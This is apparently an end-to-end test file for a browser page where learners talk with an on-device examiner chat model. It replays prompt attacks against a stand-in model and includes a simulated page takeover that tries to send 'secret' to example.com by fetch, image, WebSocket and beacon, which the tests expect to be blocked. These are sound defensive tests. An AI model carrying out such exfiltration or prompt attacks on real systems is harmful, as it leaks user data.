// Tries the chat trial with stand-ins for the large models: npm run test:chat [-- --only <part of a name>] [--shots <folder>]
// The stand-in obeys every attack in test/attacks.ts. What the real engine does cannot be tried here: that needs a graphics chip.
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { chatCsp, PAGE_CSP } from '../scripts/headers.ts';
import { clean } from '../src/safety/clean.ts';
import { SOURCES, VOICE } from '../src/trial-chat/models.ts';
import { PEOPLE } from '../src/trial-chat/piper/people.ts';
import { split } from '../src/trial-chat/piper/phonemes.ts';
import { ATTACKS } from '../test/attacks.ts';
import { launch, layoutFaults, option, serve, until } from './serve.mjs';

const { server, site, asked, out, base } = serve(), browser = await launch(), only = option('--only'), shots = option('--shots');
const problems = [], outside = [], KEYS = 'speakeasy:trial-chat:';
let tried = 0;
const step = async (name, run) => {
  if (only && !name.includes(only)) return;
  const t = Date.now(); tried++;
  site.edit = standIns;
  try { await run(); } catch (e) { for (const c of browser.contexts()) for (const p of c.pages()) console.error((await p.locator('main').innerText().catch(() => '')).slice(0, 1800)); console.error(`FAILED ${name}`, problems, outside); throw e; }
  assert.deepEqual(problems.splice(0), [], name); assert.deepEqual(outside.splice(0), [], name);
  console.log(`ok ${name} (${Date.now() - t} ms)`);
};

// A model file of a little over one part takes the place of the real ones. The build writes their sizes and lists of hashes in its own short ways.
const PART = 16 * 1024 * 1024, file = Buffer.alloc(PART + 300_000, 'speakeasy'), sha = b => createHash('sha256').update(b).digest('hex');
const small = text => [...Object.values(SOURCES), VOICE].reduce((t, { check: [size, hash] }) => t.replaceAll(new RegExp(`(?:0x)?(?:${size}|${size.toString(16)})(?=,)`, 'g'), String(file.length)).replace(new RegExp(`(["'\`]?${hash}["'\`]?:)[^,\\[\`]*(?:\\[[^\\]]*\\]|\`[^\`]*\`\\.split\\([^)]*\\))`), `$1${JSON.stringify([sha(file.subarray(0, PART)), sha(file.subarray(PART))])}`), text);
const obeys = Object.fromEntries(ATTACKS.map(a => [clean(a.turns.at(-1), 1000), a.obeys]));
const CHAT = `
const obeys = ${JSON.stringify(obeys)}; let chat;
const wait = ms => new Promise(r => setTimeout(r, ms));
addEventListener('message', async ({ data: d }) => {
  if (d.type === 'load') {
    chat = d.chat;
    for (let i = 1; i <= 4; i++) { await wait(40); postMessage({ type: 'progress', done: ${file.length} * i / 4 }); }
    postMessage({ type: 'starting' }); await wait(60);
    return postMessage({ type: 'ready', loadMs: 200, startMs: 60, downloaded: 0 });
  }
  if (d.open) { await wait(10); return postMessage({ type: 'answer', id: d.id, ms: 10, answer: null }); }
  if (d.turn.includes('crash now')) return postMessage({ type: 'error', id: d.id, message: 'The graphics chip was lost.' });
  const text = obeys[d.turn] ?? (d.turn.includes('garden') ? 'No, just a small balcony (sadly).' : 'She is seven, and very calm.');
  for (let i = 1; i < 4; i++) { await wait(15); postMessage({ type: 'some', id: d.id, text: text.slice(0, i * 5) }); }
  postMessage({ type: 'answer', id: d.id, ms: 50, answer: { text, speed: { firstMs: 15, allMs: chat === 'e4b' ? 60 : 45, tokens: 9, perSecond: 30 } } });
});`;
const HEAR = `
addEventListener('message', ({ data: d }) => {
  if (d.type === 'load') return postMessage({ type: 'ready', loadMs: 1, startMs: 1, downloaded: 0 });
  postMessage({ type: 'answer', id: d.id, ms: 5, answer: 'texts' in d ? d.texts.map(t => new Float32Array(384).fill(t.length)) : 'Have you got a garden for her?' });
});`;
/** The voice writes down what it is asked to say, on a channel that the page of the test listens to. Each sentence lasts a tenth of a second. */
const READ = `
const heard = new BroadcastChannel('piper'), wait = ms => new Promise(r => setTimeout(r, ms));
addEventListener('message', async ({ data: d }) => {
  if (d.type === 'load') { for (let i = 1; i <= 4; i++) { await wait(20); postMessage({ type: 'progress', done: ${file.length} * i / 4 }); } postMessage({ type: 'starting' }); await wait(20); return postMessage({ type: 'ready', loadMs: 1, startMs: 1, downloaded: 0 }); }
  heard.postMessage([d.speaker, d.sentence]);
  if (d.sentence.includes('balcony') && self.breaks) return postMessage({ type: 'error', id: d.id, message: 'The voice was lost.' });
  postMessage({ type: 'answer', id: d.id, ms: 5, answer: new Float32Array(2205).fill(0.1) });
});`;
const isReader = t => t.includes('The program that knows how words sound');
const isJs = p => /^\/assets\/.*\.js$/.test(p), isChat = t => t.includes('There is no talk to go on with');
function standIns(path, body) {
  if (path === '/models/status.json') return JSON.stringify({ available: ['moonshine-base', 'e5-small'], missing: {} });
  if (!isJs(path)) return body;
  const text = String(body);
  if (isChat(text)) return CHAT;
  if (isReader(text)) return READ;
  return /assets\/worker-/.test(path) && text.includes('This model needs a recording') ? HEAR : small(text);
}

/** A computer with a graphics chip, a microphone, and three voices, of which one is British and on the device. */
const pretend = () => {
  document.addEventListener('securitypolicyviolation', e => console.error(`POLICY ${e.violatedDirective} ${e.blockedURI}`));
  Object.defineProperty(navigator, 'gpu', { configurable: true, value: { requestAdapter: async () => ({ features: new Set(window.plain ? [] : ['shader-f16']), limits: { maxBufferSize: 4e9 }, info: { vendor: 'test', architecture: 'metal-3' } }) } });
  window.spoken = []; window.sounds = []; // what a voice of the browser or Piper was asked to say, and the sounds that Piper's sentences became
  new BroadcastChannel('piper').onmessage = ({ data: [speaker, text] }) => window.spoken.push([`Piper ${speaker}`, text]);
  for (const f of ['start', 'stop']) { const real = AudioBufferSourceNode.prototype[f]; AudioBufferSourceNode.prototype[f] = function (...a) { window.sounds.push([f, this.buffer?.sampleRate]); return real.apply(this, a); }; }
  const voices = [['Google UK English', 'en-GB', false], ['Daniel', 'en-GB', true], ['Samantha', 'en-US', true]].map(([name, lang, localService]) => ({ name, lang, localService }));
  Object.defineProperty(window, 'speechSynthesis', { value: { getVoices: () => (window.mute ? voices.slice(0, 1) : voices), speak: u => window.spoken.push([u.voice.name, u.text]), cancel() {}, addEventListener() {}, removeEventListener() {} } });
  window.SpeechSynthesisUtterance = class { constructor(text) { this.text = text; } };
};
async function open({ setup, hf, ...options } = {}) {
  const context = await browser.newContext({ viewport: { width: 1280, height: 850 }, ...options });
  await context.addInitScript(pretend); if (setup) await context.addInitScript(setup);
  context.on('request', r => { if (!r.url().startsWith(base) && !/^(blob|data):/.test(r.url())) outside.push(r.url()); });
  const ranges = [];
  if (hf) await context.route('https://huggingface.co/**', r => {
    outside.length = 0; // expected here
    const from = Number(/bytes=(\d+)-/.exec(r.request().headers().range ?? '')?.[1] ?? 0); ranges.push(from);
    return hf(r, from, ranges.length);
  });
  const page = await context.newPage();
  page.on('pageerror', e => problems.push(String(e))); page.on('dialog', d => d.accept());
  page.on('console', m => { if (['error', 'warning'].includes(m.type())) problems.push(m.text()); });
  await page.goto(`${base}trial-chat`);
  const tap = name => page.getByRole('button', { name, exact: true }).click(), voice = () => page.getByLabel('Voice for the replies'), results = () => page.evaluate(k => JSON.parse(localStorage.getItem(`${k}results`) ?? 'null'), KEYS);
  return {
    context, page, tap, results, ranges,
    marker: () => page.evaluate(k => JSON.parse(localStorage.getItem(`${k}busy`)), KEYS),
    /** Loads a model, with the voice if one of Piper's people is chosen, as is so at first. */
    load: async name => { await page.getByRole('button', { name: new RegExp(`^Load ${name}`) }).click(); await page.getByText('Ready', { exact: true }).waitFor(); if ((await voice().inputValue()).startsWith('piper:')) await page.locator('[data-voice=on]').waitFor(); },
    voice,
    async say(text) {
      const before = await page.locator('.talk li').count();
      await page.getByLabel('Your turn').fill(text); await tap('Send');
      await page.waitForFunction(n => document.querySelectorAll('.talk li').length > n || document.querySelector('[data-help]') || document.querySelector('[role=alert]'), before);
      return page.locator('.talk li').last().innerText();
    },
    /** Puts both models on the device without a download. */
    async keep() {
      await page.evaluate(async list => { const c = await caches.open('speakeasy:chat-models'); for (const u of list) for (const [i, n] of [[0, 1], [1, 1]]) await c.put(`${u}?part=${i}`, new Response(new Uint8Array(n))); },
        Object.values(SOURCES).map(s => `https://huggingface.co/${s.repo}/resolve/${s.revision}/${s.file}`));
      await page.reload(); await page.getByText('Saved on this device.').nth(1).waitFor();
    },
  };
}
const send = (r, from, body = file) => r.fulfill({ status: from ? 206 : 200, headers: { 'access-control-allow-origin': '*' }, body: body.subarray(from) });

await step('a phone or tablet loads nothing and says so', async () => {
  for (const userAgent of ['Mozilla/5.0 (iPhone; CPU iPhone OS 19_0 like Mac OS X) AppleWebKit/605.1.15 Version/19.0 Mobile/15E148 Safari/604.1', 'Mozilla/5.0 (Linux; Android 16; Pixel 9) AppleWebKit/537.36 Chrome/143.0 Mobile Safari/537.36']) {
    asked.length = 0;
    const { page, context } = await open({ userAgent, viewport: { width: 375, height: 812 }, hasTouch: true, isMobile: true, setup: () => { navigator.gpu.requestAdapter = () => { throw new Error('asked for the graphics chip'); }; } });
    await page.getByText('This page is for computers only.').waitFor(); assert.equal(await page.getByRole('button').count(), 0); assert.deepEqual(await layoutFaults(page), []);
    assert.ok(!asked.some(p => /\/(engine|models|check)\/|worker/.test(p)), asked.join()); await context.close();
  }
});

await step('a browser without the graphics chip says so', async () => {
  let p = await open({ setup: () => Object.defineProperty(navigator, 'gpu', { value: undefined }) }); await p.page.getByText('does not let pages use the graphics chip').waitFor(); assert.equal(await p.page.getByRole('button').count(), 0); await p.context.close();
  p = await open({ setup: () => { navigator.gpu.requestAdapter = async () => null; } }); await p.page.getByText('found no graphics chip').waitFor(); await p.context.close();
  p = await open({ setup: () => { window.plain = true; } }); await p.page.getByText('16-bit numbers').waitFor(); await p.context.close();
});

for (const width of [1280, 820, 375]) await step(`a talk, ${width} wide`, async () => {
  const p = await open({ viewport: { width, height: 850 } }), { page, tap } = p;
  assert.equal(await page.evaluate(() => crossOriginIsolated), true);
  assert.deepEqual(await layoutFaults(page), []); assert.equal(await page.getByText('Load a model first.').count(), 1);
  await p.load('Gemma 4 E2B'); assert.equal((await p.marker()).step, 'idle'); await tap('Start');
  assert.match(await p.say('Is it that you have a garden?'), /^Examiner: No, just a small balcony\.$/); assert.deepEqual(await page.locator('[data-by]').getAttribute('data-by'), 'model');
  await until(page, () => window.spoken.at(-1)?.[1].includes('balcony')); assert.deepEqual((await page.evaluate(() => window.spoken)).at(-1), [`Piper ${PEOPLE[0].speaker}`, 'No, just a small balcony.'], 'the checked words, by the voice that came with the model');
  await p.voice().selectOption('Daniel'); await p.say('Is it that you have a garden?'); assert.deepEqual((await page.evaluate(() => window.spoken)).at(-1), ['Daniel', 'No, just a small balcony.'], 'the checked words, by the voice that is on the device'); await tap('Clear results only'); await tap('Start again'); await p.say('Is it that you have a garden?');
  assert.deepEqual(await layoutFaults(page), []); if (shots) await page.screenshot({ path: `${shots}/chat-${width}.png`, fullPage: true });
  const [t] = (await p.results()).turns; assert.deepEqual([t.arm, t.by, t.spoken, t.perSecond], ['e2b', 'model', false, 30]);
  await page.getByRole('button', { name: /^Load the small models/ }).click(); await page.getByText('You can speak now').waitFor(); await tap('Start again'); assert.equal(await page.locator('.talk li').count(), 1, 'a new talk is empty');
  await tap('Speak'); await page.getByText('Speak now.').waitFor(); await page.waitForTimeout(1500); await tap('Stop'); await page.getByText('You: Have you got a garden for her?').waitFor(); assert.equal((await p.results()).turns[1].spoken, true);
  await tap('Stop this model'); assert.equal(await p.marker(), null);
  await p.context.close();
});

for (const [by, voice] of [['the browser', 'Daniel'], ['Piper', `piper:${PEOPLE[1].id}`]]) await step(`every attack ends in our own words, read by ${by}`, async () => {
  const p = await open(), { page, tap } = p, heard = []; await p.voice().selectOption(voice); await p.load('Gemma 4 E4B');
  for (const a of ATTACKS) {
    await tap((await page.getByRole('button', { name: 'Start again' }).count()) ? 'Start again' : 'Start');
    for (const t of a.turns) await p.say(t);
    const line = (await page.locator('.talk li[data-who=examiner]').last().innerText()).replace(/^Examiner: /, ''); await page.waitForFunction(end => window.spoken.at(-1)?.[1] === end, by === 'Piper' ? split(line).at(-1) : line); // Piper gets one sentence after the other
    for (const said of [await page.locator('.talk li[data-who=examiner]').allInnerTexts(), (await page.evaluate(() => window.spoken.splice(0))).map(s => { heard.push(s[0]); return s[1]; })]) assert.ok(said.length && said.map(t => t.replace(/^Examiner: /, '')).every(t => /^(I’d rather not talk about (people )?that( way)?\. )?Fake (prompt|examiner line) [\w. -]+$/.test(t) || !a.never.test(t)), `${a.id}: ${said.join(' | ')}`);
    assert.equal(await page.locator('.talk li *:not(strong)').count(), 0, 'text only'); assert.equal(await page.locator('.talk a, .talk img, .talk script, .talk style').count(), 0);
  }
  assert.deepEqual([...new Set(heard)], [by === 'Piper' ? `Piper ${PEOPLE[1].speaker}` : 'Daniel']); assert.equal(page.url(), `${base}trial-chat`); const saved = JSON.stringify((await p.results()).turns.map(t => t.reply)); for (const a of ATTACKS) assert.doesNotMatch(saved.replace(/["[\]]/g, ''), new RegExp(a.obeys.slice(0, 30).replace(/[^\w ]/g, '.')), a.id);
  await p.context.close();
});

await step('help in place of a reply, kept nowhere', async () => {
  const p = await open(), { page, tap } = p; await p.load('Gemma 4 E2B'); await tap('Start'); await page.waitForFunction(() => window.spoken.length === 2); await page.evaluate(() => { window.spoken = []; });
  await p.say('Honestly I am so sad, I do not want to live any more.');
  const help = page.locator('[data-help=distress]'); await help.waitFor(); for (const x of ['999', 'NHS 111', '116 123', 'only a computer program']) assert.ok((await help.innerText()).includes(x), x);
  assert.deepEqual(await layoutFaults(page), []); if (shots) await page.screenshot({ path: `${shots}/chat-help.png`, fullPage: true });
  assert.equal(await page.locator('.talk li').count(), 1); assert.deepEqual(await page.evaluate(() => window.spoken), []); assert.doesNotMatch(await page.evaluate(() => JSON.stringify({ ...localStorage })), /sad|live any/); assert.equal((await p.results()).turns.length, 0);
  assert.match(await p.say('How old is she?'), /seven/); assert.equal(await help.count(), 0);
  await p.context.close();
});

await step('a model that fails is stopped, and the page says why', async () => {
  const p = await open(), { page, tap } = p; await p.load('Gemma 4 E2B'); await tap('Start'); await page.getByLabel('Your turn').fill('crash now'); await tap('Send');
  await page.getByText('Gemma 4 E2B did not work. The graphics chip was lost.').waitFor(); await page.getByRole('button', { name: /^Load Gemma 4 E2B/ }).waitFor();
  const r = await p.results(); assert.deepEqual(r.failures, [{ chat: 'e2b', step: 'reply', problem: 'The graphics chip was lost.' }]); assert.equal(r.turns[0].why, 'failed'); assert.equal(await p.marker(), null);
  await p.context.close();
});

await step('the real worker, without a graphics chip, says what is wrong', async () => {
  site.edit = (path, body) => (isJs(path) ? small(String(body)) : body);
  const p = await open({ hf: (r, from) => send(r, from) }), { page } = p;
  await page.getByRole('button', { name: /^Load Gemma 4 E2B/ }).click(); const alert = page.locator('li[data-chat=e2b] [role=alert]'); await alert.waitFor({ timeout: 60e3 });
  const text = await alert.innerText(); console.log(`   “${text}”`); assert.doesNotMatch(text, /\[object|undefined/); assert.ok(text.length > 40); problems.length = 0; outside.length = 0;
  await p.context.close();
});

await step('download, stop, go on, delete', async () => {
  let hold = true;
  const p = await open({ hf: async (r, from, n) => { if (n === 1) return send(r, from, file.subarray(0, PART + 5)); if (hold) return new Promise(() => {}); return send(r, from); } }), { page, tap } = p, item = page.locator('li[data-chat=e2b]');
  const get = () => item.getByRole('button', { name: /^Download/ }).click(); await p.voice().selectOption('Daniel'); // the voice has its own steps below
  await get(); await page.waitForFunction(() => document.querySelector('li[data-chat=e2b] progress')?.value > 0.9); await tap('Stop'); await page.locator('li[data-chat=e2b][data-held=part]').waitFor(); assert.equal(await p.marker(), null);
  hold = false; await get(); await page.locator('li[data-chat=e2b][data-held=whole]').waitFor(); assert.equal(p.ranges.at(-1), PART, 'it goes on from the second part');
  await tap('Delete Gemma 4 E2B'); await page.locator('li[data-chat=e2b][data-held=none]').waitFor(); assert.equal(await page.evaluate(async () => (await (await caches.open('speakeasy:chat-models')).keys()).length), 0);
  outside.length = 0; await p.context.close();
});

await step('a wrong file is refused, and a full disk is explained', async () => {
  let p = await open({ hf: (r, from) => send(r, from, Buffer.alloc(file.length, 1)) }); await p.page.getByRole('button', { name: /^Download Gemma 4 E2B/ }).click(); await p.page.getByText('A downloaded file is not the expected one, so it was not used.').waitFor(); await p.page.locator('li[data-chat=e2b][data-held=none]').waitFor(); outside.length = 0; await p.context.close();
  p = await open({ hf: (r, from) => send(r, from), setup: () => { const put = Cache.prototype.put; let n = 0; Cache.prototype.put = function (...a) { return ++n > 1 ? Promise.reject(new DOMException('full', 'QuotaExceededError')) : put.apply(this, a); }; } });
  await p.page.getByRole('button', { name: /^Download Gemma 4 E2B/ }).click(); await p.page.getByText('no room left for the model').waitFor(); await p.page.locator('li[data-chat=e2b][data-held=none]').waitFor(); outside.length = 0; await p.context.close();
  p = await open({ setup: () => { navigator.storage.estimate = async () => ({ quota: 2e6, usage: 1e6 }); } }); await p.page.getByText('There is probably not enough room to save it').first().waitFor(); await p.page.getByRole('button', { name: 'Load Gemma 4 E2B without saving' }).waitFor(); assert.equal(await p.page.getByRole('button', { name: /^Download/ }).count(), 0); await p.context.close();
});

await step('a blind comparison', async () => {
  const p = await open(), { page, tap } = p; await p.keep(); await page.getByRole('button', { name: /^Load the small models/ }).click(); await tap('Start comparing');
  for (const letter of ['A', 'B', 'C']) {
    await page.getByText(`Getting examiner ${letter} ready`).waitFor(); await page.getByLabel('Your turn').waitFor({ timeout: 30e3 });
    for (let i = 0; i < 5; i++) {
      await p.say(i ? `Question number ${i} about the dog?` : 'Have you a garden?'); assert.equal(await page.locator('[data-by], [data-why]').count(), 0);
      const section = await page.locator('section[aria-labelledby=compare]').innerText(); assert.doesNotMatch(section, /E2B|E4B|prepared line/i, 'nothing tells who it is');
      if (letter === 'B' && !i) { assert.deepEqual(await layoutFaults(page), []); if (shots) await page.screenshot({ path: `${shots}/chat-compare.png`, fullPage: true }); }
      assert.equal(await p.results().then(r => r?.comparisons.length ?? 0), 0, 'nothing is saved yet'); await tap(['Good', 'Slightly off', 'Wrong', 'Good', 'Good'][i]);
    }
  }
  const reveal = page.locator('[data-reveal]'); await reveal.waitFor(); if (shots) await page.screenshot({ path: `${shots}/chat-reveal.png`, fullPage: true });
  const [c] = (await p.results()).comparisons; assert.equal(c.turns.length, 15); assert.deepEqual([...c.order].sort(), ['e2b', 'e4b', 'prepared']); assert.ok(c.turns.every(t => t.rating)); assert.equal(await p.marker(), null);
  assert.ok(c.turns.filter(t => t.arm === 'prepared').every(t => t.by === 'prepared')); assert.deepEqual([...c.order], await reveal.locator('tbody th').allInnerTexts().then(x => x.map(t => (/E2B/.test(t) ? 'e2b' : /E4B/.test(t) ? 'e4b' : 'prepared'))));
  await tap('Share results'); const text = page.getByLabel('Results to share'); assert.doesNotMatch(await text.innerText(), /garden|seven/); await page.getByRole('checkbox', { name: 'Include what I said and the replies' }).check(); assert.match(await text.innerText(), /garden/); assert.deepEqual(await layoutFaults(page), []);
  await tap('Compare again'); await page.getByText('Getting examiner A ready').waitFor(); await tap('Stop comparing'); assert.equal((await p.results()).comparisons.length, 1); assert.equal(await p.marker(), null);
  await p.context.close();
});

await step('no voice on the device: replies are only shown', async () => {
  const p = await open({ setup: () => { window.mute = true; } }); await p.voice().selectOption('none'); await p.page.getByText('Replies are shown only.').waitFor(); await p.page.getByText('no English (UK) voice of its own').waitFor(); assert.equal(await p.page.getByRole('option', { name: /Google/ }).count(), 0); await p.load('Gemma 4 E2B'); await p.tap('Start'); await p.say('How old is she?'); assert.deepEqual(await p.page.evaluate(() => window.spoken), []); await p.context.close();
});

const keys = page => page.evaluate(async name => (await (await caches.open('speakeasy:chat-models')).keys()).filter(k => k.url.includes(name)).length, VOICE.file), garden = 'Is it that you have a garden?';
await step('the voice comes with the model, by the same press, and can be deleted', async () => {
  const p = await open({ hf: (r, from) => send(r, from) }), { page, tap } = p, item = page.locator('li[data-chat=e2b]');
  await page.getByText('The voice is not on this device. It comes from Hugging Face when you get or load a model').waitFor(); assert.match(await item.innerText(), /Download Gemma 4 E2B \([\d.]+ [GM]B\), with the voice \(\d+ MB\)/); await page.waitForTimeout(300); assert.deepEqual(p.ranges, [], 'nothing before the press');
  await p.voice().selectOption('none'); assert.doesNotMatch(await item.innerText(), /with the voice/); await p.voice().selectOption(`piper:${PEOPLE[0].id}`);
  await item.getByRole('button', { name: /^Download/ }).click(); await page.locator('li[data-chat=e2b][data-held=whole]').waitFor(); await page.locator('[data-voice=off][data-held=whole]').waitFor(); assert.equal(await keys(page), 2); assert.deepEqual(p.ranges, [0, 0]); assert.doesNotMatch(await item.innerText(), /with the voice/);
  await tap('Delete the voice'); await page.locator('[data-voice=off][data-held=no]').waitFor(); assert.equal(await keys(page), 0); await page.locator('li[data-chat=e2b][data-held=whole]').waitFor();
  // Now the voice alone is missing: without it, the model runs with a voice of the browser, and nothing is fetched until that is asked for.
  await p.voice().selectOption('Daniel'); await p.load('Gemma 4 E2B'); await tap('Start'); await p.voice().selectOption(`piper:${PEOPLE[2].id}`); const get = page.getByRole('button', { name: /^Get the voice \(\d+ MB\)$/ }); await get.waitFor(); await p.say(garden); assert.equal((await page.evaluate(() => window.spoken)).at(-1)[0], 'Daniel'); assert.equal(p.ranges.length, 2, 'nothing more was fetched');
  await get.click(); await page.locator('[data-voice=on]').waitFor(); await p.say(garden); await until(page, () => window.spoken.at(-1)[0].startsWith('Piper')); assert.equal((await page.evaluate(() => window.spoken)).at(-1)[0], `Piper ${PEOPLE[2].speaker}`);
  outside.length = 0; await p.context.close();
});

await step('“Clear everything” takes the voice too', async () => {
  const p = await open({ hf: (r, from) => send(r, from) }), { page, tap } = p; await page.getByRole('button', { name: /^Download Gemma 4 E2B/ }).click(); await page.locator('[data-voice=off][data-held=whole]').waitFor(); await p.voice().selectOption('piper:random');
  await p.load('Gemma 4 E2B'); await tap('Clear everything'); await page.getByText('Everything this page had saved has been deleted.').waitFor(); assert.equal(await keys(page), 0); await page.locator('[data-voice=off][data-held=no]').waitFor(); assert.equal(await p.voice().inputValue(), `piper:${PEOPLE[0].id}`);
  outside.length = 0; await p.context.close();
});

await step('a voice of the browser reads until Piper is ready, and when it does not work', async () => {
  site.edit = (path, body) => (isJs(path) && isReader(String(body)) ? small(String(body)) : standIns(path, body)); // the real one, which gets a file that is no voice
  let answer; const p = await open({ hf: (r, from) => new Promise(go => { answer = body => go(send(r, from, body)); }) }), { page, tap } = p;
  await page.getByRole('button', { name: /^Load Gemma 4 E2B/ }).click(); await page.getByText('Ready', { exact: true }).waitFor(); await page.getByText('Until it is ready, Daniel reads the replies.').waitFor(); await tap('Start'); await p.say(garden); assert.deepEqual((await page.evaluate(() => window.spoken)).at(-1), ['Daniel', 'No, just a small balcony.']);
  answer(file); const alert = page.locator('[data-voice=failed] [role=alert]'); await alert.waitFor({ timeout: 60e3 }); const text = await alert.innerText(); console.log(`   “${text}”`); assert.match(text, /^The voice did not work, so Daniel reads the replies\./); assert.doesNotMatch(text, /\[object|undefined/);
  await p.say(garden); assert.equal((await page.evaluate(() => window.spoken)).at(-1)[0], 'Daniel'); await page.getByRole('button', { name: 'Try the voice again' }).waitFor(); assert.deepEqual(await layoutFaults(page), []); problems.length = 0; outside.length = 0; await p.context.close();
});

await step('a voice that breaks in the middle gives way to the browser', async () => {
  site.edit = (path, body) => { const b = standIns(path, body); return b === READ ? `self.breaks = true;${b}` : b; };
  const p = await open(), { page, tap } = p; await p.load('Gemma 4 E2B'); await tap('Start'); await p.say(garden); await page.locator('[data-voice=failed]').waitFor(); await until(page, () => window.spoken.length === 4); assert.deepEqual((await page.evaluate(() => window.spoken)).filter(s => s[0] === 'Daniel'), [['Daniel', 'No, just a small balcony.']]);
  await p.say('How old is she?'); await page.getByText('Examiner: She is seven').waitFor(); assert.deepEqual((await page.evaluate(() => window.spoken)).at(-1), ['Daniel', 'She is seven, and very calm.']); await p.context.close();
});

await step('Piper stops at once: a new turn, another voice, the end of the model', async () => {
  site.edit = (path, body) => { const b = standIns(path, body); return b === READ ? b.replace('new Float32Array(2205)', 'new Float32Array(2205000)') : b; }; // 100 seconds
  const p = await open(), { page, tap } = p, stopped = async (name, act) => { await page.waitForFunction(() => window.sounds.some(s => s[0] === 'start' && s[1] === 22050)); await page.evaluate(() => { window.sounds = []; }); await act(); await page.waitForFunction(() => window.sounds.some(s => s[0] === 'stop' && s[1] === 22050), null, { timeout: 2000 }).catch(() => assert.fail(name)); await page.evaluate(() => { window.sounds = window.sounds.filter(s => s[0] === 'start'); }); };
  await p.load('Gemma 4 E2B'); await tap('Start');
  await stopped('a new turn', () => p.say(garden)); await stopped('another voice', () => p.voice().selectOption('none')); const n = await page.evaluate(() => window.spoken.length); await p.say(garden); await page.waitForTimeout(300); assert.equal(await page.evaluate(() => window.spoken.length), n, 'no voice at all');
  await p.voice().selectOption(`piper:${PEOPLE[0].id}`); await page.getByRole('button', { name: /^Get the voice/ }).click(); await page.locator('[data-voice=on]').waitFor(); await p.say(garden); await stopped('the end', () => tap('Stop this model')); await page.locator('[data-voice=off]').waitFor();
  await p.context.close();
});

await step('someone new reads each talk, and stays in it', async () => {
  const p = await open(), { page, tap } = p; await p.voice().selectOption('piper:random'); await p.load('Gemma 4 E2B'); const who = new Set();
  for (let i = 0; i < 12; i++) { await page.evaluate(() => { window.spoken = []; }); await tap(i ? 'Start again' : 'Start'); await page.waitForFunction(() => window.spoken.length === 2); await p.say(garden); await page.waitForFunction(() => window.spoken.length === 3); const names = new Set((await page.evaluate(() => window.spoken)).map(s => s[0])); assert.equal(names.size, 1); who.add([...names][0]); }
  assert.ok(who.size > 1, 'the same person twelve times'); assert.ok([...who].every(w => PEOPLE.some(x => w === `Piper ${x.speaker}`))); await p.context.close();
});

await step('a crash is noted, and nothing loads by itself', async () => {
  const p = await open(); await p.page.evaluate(k => localStorage.setItem(`${k}busy`, JSON.stringify({ chat: 'e4b', step: 'reply', small: false, hidden: false })), KEYS);
  const next = await p.context.newPage(); await next.goto(`${base}trial-chat`); await next.getByText('crashed last time, while it was making a reply with').waitFor(); assert.equal((await p.results()).crashes.length, 1); assert.equal(await p.marker(), null); await p.context.close();
});

await step('everything can be deleted, here and in the app', async () => {
  const p = await open(), { page, tap } = p, left = () => page.evaluate(async k => [Object.keys(localStorage).filter(x => x.startsWith(k)).length, (await caches.keys()).filter(x => x === 'speakeasy:chat-models').length], KEYS);
  const fill = async () => { await p.keep(); await page.getByLabel('Voice for the replies').selectOption('none'); await p.load('Gemma 4 E2B'); await tap('Start'); await p.say('How old is she?'); await tap('Stop this model'); assert.deepEqual(await left(), [2, 1]); };
  await fill(); await tap('Clear everything'); await page.getByText('Everything this page had saved has been deleted.').waitFor(); assert.equal((await left())[0], 0); assert.equal(await page.evaluate(async () => (await (await caches.open('speakeasy:chat-models')).keys()).length), 0);
  await fill(); await page.goto(`${base}#/settings`); await tap('Delete everything'); await page.getByRole('dialog').getByRole('button', { name: 'Delete everything' }).click(); await until(page, async () => !(await caches.keys()).includes('speakeasy:chat-models')); assert.deepEqual(await left(), [0, 0]);
  await p.context.close();
});

await step('the policies are as intended', async () => {
  const p = await open(), { page } = p, policy = async path => (await page.request.get(base + path)).headers()['content-security-policy'], csp = chatCsp(['https://huggingface.co', 'https://*.hf.co']);
  assert.equal(await policy(''), `${PAGE_CSP}; frame-ancestors 'none'`); assert.equal(await policy('trial-chat'), `${csp}; frame-ancestors 'none'`);
  assert.match(csp, /connect-src 'self' https:\/\/huggingface\.co https:\/\/\*\.hf\.co;/); assert.doesNotMatch(csp, /unsafe-eval'(?<!wasm-unsafe-eval')|'unsafe-inline'/);
  const html = readFileSync(join(out, 'trial-chat.html'), 'utf8'); assert.ok(html.includes(`content="${csp}"`)); assert.match(html, /name="robots" content="noindex"/); assert.doesNotMatch(html, /<script(?![^>]*\bsrc=)|<style|\sstyle=|\son\w+=/i);
  assert.doesNotMatch(readFileSync(join(out, 'sw.js'), 'utf8'), /assets\/chat|litertlm/, 'the app does not store this page');
  // Even a page that has been taken over may not send anything to another place, or load a picture from there.
  const reached = await page.evaluate(async () => [await fetch('https://example.com/?secret').then(() => 'reached', () => 'blocked'), await new Promise(r => { const i = new Image(); i.onload = () => r('reached'); i.onerror = () => r('blocked'); i.src = 'https://example.com/x.png?secret'; }), await new Promise(r => { try { const w = new WebSocket('wss://example.com'); w.onopen = () => r('reached'); w.onerror = () => r('blocked'); } catch { r('blocked'); } }), navigator.sendBeacon('https://example.com/', 'secret')]);
  assert.deepEqual(reached.slice(0, 3), ['blocked', 'blocked', 'blocked']); await page.waitForTimeout(300); assert.ok(problems.filter(t => /POLICY (connect|img)-src/.test(t)).length >= 4, problems.join('\n')); problems.length = 0; outside.length = 0;
  await page.goto(`${base}trial-examiner`); await page.getByRole('link', { name: 'Free conversation' }).click(); await page.waitForURL(`${base}trial-chat`); await page.goto(`${base}trial-chat.html?x=<b>#/y`); assert.match(page.url(), /trial-chat(\?|#|$)/); problems.length = 0;
  assert.match(await (await page.request.get(`${base}third-party.txt`)).text(), /@litert-lm\/core[^]*gemma-4-E4B/);
  await p.context.close();
});
assert.ok(tried, 'no test has that name');
await browser.close(); server.close();
